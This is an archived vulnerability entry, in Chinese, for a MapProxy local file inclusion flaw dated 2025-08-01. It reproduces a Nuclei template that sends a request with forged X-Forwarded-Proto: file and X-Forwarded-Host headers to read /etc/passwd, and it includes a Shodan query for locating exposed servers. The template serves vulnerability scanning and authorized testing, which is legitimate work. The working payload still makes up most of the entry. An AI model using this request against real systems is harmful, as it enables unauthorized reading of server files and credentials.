---
title: 'mapproxy-file-read: MapProxy - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: mapproxy
product: MapProxy
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/mapproxy-file-read.yaml
biupoc_url: https://poc.biu.life/ti/aVfB5kKkW94lhHyWlt6sz65Ky51np5bouimf9RuktJ_7NFJx9ql41vbpXET7py4jxAnIe_sX5awijXwI6ahnhfHBQb6orws
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/mapproxy-file-read.yaml
- https://cve.imfht.com/poc_detail/7ba261839b34229dcc304b0f5d5aa0a5b8841d68
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.8
- https://s4e.io/tools/mapproxy-local-file-inclusion-scanner
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
---

# mapproxy-file-read: MapProxy - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aVfB5kKkW94lhHyWlt6sz65Ky51np5bouimf9RuktJ_7NFJx9ql41vbpXET7py4jxAnIe_sX5awijXwI6ahnhfHBQb6orws) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MapProxy
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

MapProxy improperly validates and processes X-Forwarded headers, allowing attackers to construct file:// URLs that bypass access controls and read local files through local file inclusion vulnerability.

## PoC

```yaml
id: mapproxy-file-read

info:
  name: MapProxy - Local File Inclusion
  author: xbow,DhiyaneshDk
  severity: high
  description: |
    MapProxy improperly validates and processes X-Forwarded headers, allowing attackers to construct file:// URLs that bypass access controls and read local files through local file inclusion vulnerability.
  impact: |
    An attacker can exploit this vulnerability to read sensitive local files like /etc/passwd, configuration files, and other system files, potentially exposing sensitive information.
  remediation: |
    Update MapProxy to a patched version that properly validates X-Forwarded headers and restricts file:// URL schemes in proxy configurations.
  reference:
    - https://github.com/mapproxy/mapproxy
    - https://mapproxy.org
  classification:
    cwe-id: CWE-22,CWE-73
  metadata:
    verified: true
    max-request: 1
    vendor: mapproxy
    product: mapproxy
    shodan-query: 'html:"MapProxy"'
  tags: mapproxy,oss,lfi,misconfig,vuln

http:
  - raw:
      - |
        GET {{path}}?wms_capabilities&type=external HTTP/1.1
        Host: {{Hostname}}
        X-Forwarded-Proto: file
        X-Forwarded-Host: ///etc/passwd#.xml

    payloads:
      path:
        - /
        - /demo

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"
          - "MapProxy"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450220561a4ef6de3417f12f37923781552a770977411f1f5594ce040e1cfcaee80c0f022100d31e275c3abf9ed6026c8c5eae3b747ca932d9efb86eca2943d9bfb63ca535f6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mapproxy-file-read-mapproxy-local-file-inclusion.yaml`](../../pocs/2025/2025_mapproxy-file-read-mapproxy-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/mapproxy-file-read.yaml
- https://cve.imfht.com/poc_detail/7ba261839b34229dcc304b0f5d5aa0a5b8841d68
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.8
- https://s4e.io/tools/mapproxy-local-file-inclusion-scanner
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
